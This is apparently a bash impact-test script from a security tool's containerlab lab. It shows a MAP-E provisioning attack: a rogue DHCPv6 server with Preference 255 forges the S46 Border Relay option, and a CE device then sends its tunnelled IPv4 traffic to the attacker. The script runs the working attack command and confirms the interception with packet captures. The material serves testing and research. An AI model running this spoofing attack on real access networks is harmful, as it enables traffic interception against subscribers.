#!/usr/bin/env bash
# ptjanus6 MAP-E PROVISIONING-PLANE impact test (RFC 7598 S46 BR-hijack).
#
# Stands up the provisioning plane and proves the mape-s46-spoof attack has real device
# impact: a CE that provisions itself over DHCPv6 (legit_prov.py serves an S46 container whose
# OPTION_S46_BR names the REAL BR) derives its MAP address from the rule and builds its ip6tnl
# softwire to the real BR, round-tripping IPv4 - then the rogue server (Preference 255 + a
# forged OPTION_S46_BR) makes the SAME CE re-provision and build its softwire to the ATTACKER,
# so the CE's encapsulated IPv4 egresses to the attacker instead of the real BR. Measured by the
# CE's kernel tunnel `remote` AND by encapsulated packets captured AT the attacker.
#
# NOTE on fidelity (consistent with mape.clab.yml's header): a full vendor MAP BR/CE is not
# staged; the softwire is stock kernel ip6tnl (IPv4-in-IPv6) and the CE's NAPT/PSID port set is
# not modelled here (the S46-spoof prize is the BR + rule, which ARE modelled end to end).
#
# Usage (after `sudo clab deploy -t mape.clab.yml`):  sudo bash impact_provision.sh
set -uo pipefail

LAB=ptjanus6-mape
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

ACCESS=2001:db8:a::/64
REAL_BR=2001:db8:a::1          # legit Border Relay (br node)
ATTACKER=2001:db8:a::666       # attacker node (rogue BR)
SERVER_V4=203.0.113.1          # internet host on the BR's v4 uplink
CGN_V4=203.0.113.254           # BR's masquerade address

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }
cap_start(){ local n=$1 bpf=$2 out=$3 secs=$4
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -ln -i eth1 '$bpf' > $out 2>&1"; }
tun_remote(){ on ce ip -6 tunnel show mapce0 2>/dev/null | grep -oE 'remote [0-9a-f:]+' | awk '{print $2}'; }

echo "== facts =="
echo "  legit provisioner 2001:db8:a::53 serves S46 container BR=${REAL_BR}, rule 2001:db8:ce00::/40"
echo "  rogue server (attacker ${ATTACKER}) forges OPTION_S46_BR=${ATTACKER}"

onsh ce "ip -6 tunnel del ce0 2>/dev/null; ip -6 tunnel del mapce0 2>/dev/null; true"

# ---------------------------------------------------------------- 0. BASELINE (legit only)
echo "== baseline: only the legit provisioner is up =="
onbg provisioner python3 /opt/lab/legit_prov.py -i eth1 --br "$REAL_BR" --preference 100 --timeout 25
sleep 1
CE_OUT=$(on ce python3 /opt/lab/ce_provision.py -i eth1 --dev mapce0 --window 5 2>&1)
echo "$CE_OUT" | sed 's/^/    /'
CE_MAP=$(echo "$CE_OUT" | sed -n 's/.*ce_map=\([0-9a-f:]*\).*/\1/p' | tail -1)
CE_V4=$(echo "$CE_OUT" | sed -n 's/.*ipv4=\([0-9.]*\).*/\1/p' | tail -1)
BASE_REMOTE=$(tun_remote)
echo "  CE softwire remote after legit provisioning: ${BASE_REMOTE:-<none>}   (CE MAP addr ${CE_MAP}, v4 ${CE_V4})"
if [ "${BASE_REMOTE}" = "${REAL_BR}" ]; then
  ok "BASELINE: CE learned the REAL BR from the S46 container and built its softwire to ${REAL_BR}"
else no "BASELINE: CE softwire remote is '${BASE_REMOTE}', expected real BR ${REAL_BR}"; fi

# Make the real BR a working endpoint for THIS CE (decap keyed on the CE's derived MAP source)
# so the baseline is a true datapath, not just a tunnel pointer.
onsh br "ip -6 tunnel del br0 2>/dev/null; \
         ip -6 tunnel add br0 mode ipip6 remote ${CE_MAP} local ${REAL_BR} dev eth1 encaplimit none; \
         ip link set br0 up; sysctl -w net.ipv4.conf.br0.rp_filter=0 >/dev/null; \
         ip route replace 198.51.100.0/24 dev br0; \
         ip -6 route replace 2001:db8:ce00::/40 dev eth1; \
         iptables -t nat -C POSTROUTING -o eth2 -j MASQUERADE 2>/dev/null || iptables -t nat -A POSTROUTING -o eth2 -j MASQUERADE"
cap_start br "ip6 proto 4" /tmp/base-br.cap 7
cap_start internet "icmp" /tmp/base-net.cap 7
sleep 1
BASE_PING=$(on ce ping -c2 -W3 -I "$CE_V4" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
BASE_BR=$(onsh br "grep -c '${CE_MAP} > ${REAL_BR}' /tmp/base-br.cap 2>/dev/null | head -1")
BASE_NET=$(onsh internet "grep -c '${CGN_V4} > ${SERVER_V4}' /tmp/base-net.cap 2>/dev/null | head -1")
echo "  CE ping received=${BASE_PING:-0}/2 ; real BR saw ${BASE_BR:-0} encapsulated pkt(s); internet saw ${BASE_NET:-0} echo(es) from ${CGN_V4}"
if [ "${BASE_BR:-0}" -ge 1 ] && [ "${BASE_PING:-0}" -ge 1 ] && [ "${BASE_NET:-0}" -ge 1 ]; then
  ok "BASELINE datapath: CE's IPv4 encapsulated to the REAL BR, decapsulated+NAT44'd, round-tripped"
else no "BASELINE datapath incomplete (ping=${BASE_PING:-0} br=${BASE_BR:-0} net=${BASE_NET:-0})"; fi

# ---------------------------------------------------------------- 1. ATTACK (rogue BR)
echo "== attack: mape-s46-spoof (Preference 255 + forged OPTION_S46_BR=${ATTACKER}) =="
onsh ce "ip -6 tunnel del mapce0 2>/dev/null; true"
onbg provisioner python3 /opt/lab/legit_prov.py -i eth1 --br "$REAL_BR" --preference 100 --timeout 25
onbg attacker $PT mape s46-spoof --attack --i-am-authorized --target "$ACCESS" -i eth1 \
     --mode mape --br "$ATTACKER" -c 0 --timeout 25
sleep 1
CE_OUT2=$(on ce python3 /opt/lab/ce_provision.py -i eth1 --dev mapce0 --window 6 2>&1)
echo "$CE_OUT2" | sed 's/^/    /'
CE_MAP2=$(echo "$CE_OUT2" | sed -n 's/.*ce_map=\([0-9a-f:]*\).*/\1/p' | tail -1)
CE_V4=$(echo "$CE_OUT2" | sed -n 's/.*ipv4=\([0-9.]*\).*/\1/p' | tail -1)
ATK_REMOTE=$(tun_remote)
echo "  CE softwire remote after the rogue Advertise won: ${ATK_REMOTE:-<none>}"
if [ "${ATK_REMOTE}" = "${ATTACKER}" ]; then
  ok "ATTACK: Preference-255 rogue S46 container won; CE rebuilt its softwire to the ATTACKER BR ${ATTACKER}"
else no "ATTACK: CE softwire remote is '${ATK_REMOTE}', expected attacker ${ATTACKER}"; fi
# datapath proof: the CE's encapsulated IPv4 now egresses to the ATTACKER (ip6 proto 4).
cap_start attacker "ip6 proto 4" /tmp/atk.cap 7
sleep 1
on ce ping -c2 -W2 -I "$CE_V4" "$SERVER_V4" >/dev/null 2>&1
sleep 2
ATK_ENCAP=$(onsh attacker "grep -c '${CE_MAP2} > ${ATTACKER}' /tmp/atk.cap 2>/dev/null | head -1")
echo "  encapsulated (IPv4-in-IPv6) packets the CE sent to the ATTACKER BR: ${ATK_ENCAP:-0}"
onsh attacker "grep '${CE_MAP2} > ${ATTACKER}' /tmp/atk.cap 2>/dev/null | head -1 | sed 's/^/    atk: /'"
if [ "${ATK_ENCAP:-0}" -ge 1 ]; then
  ok "ATTACK datapath: the CE's IPv4 now egresses encapsulated to the attacker BR (MAP-E MITM, survey 6)"
else no "no encapsulated CE traffic captured at the attacker"; fi

echo ""
echo "============ MAP-E PROVISIONING IMPACT: ${PASS} passed, ${FAIL} failed ============"
exit $(( FAIL > 0 ? 1 : 0 ))
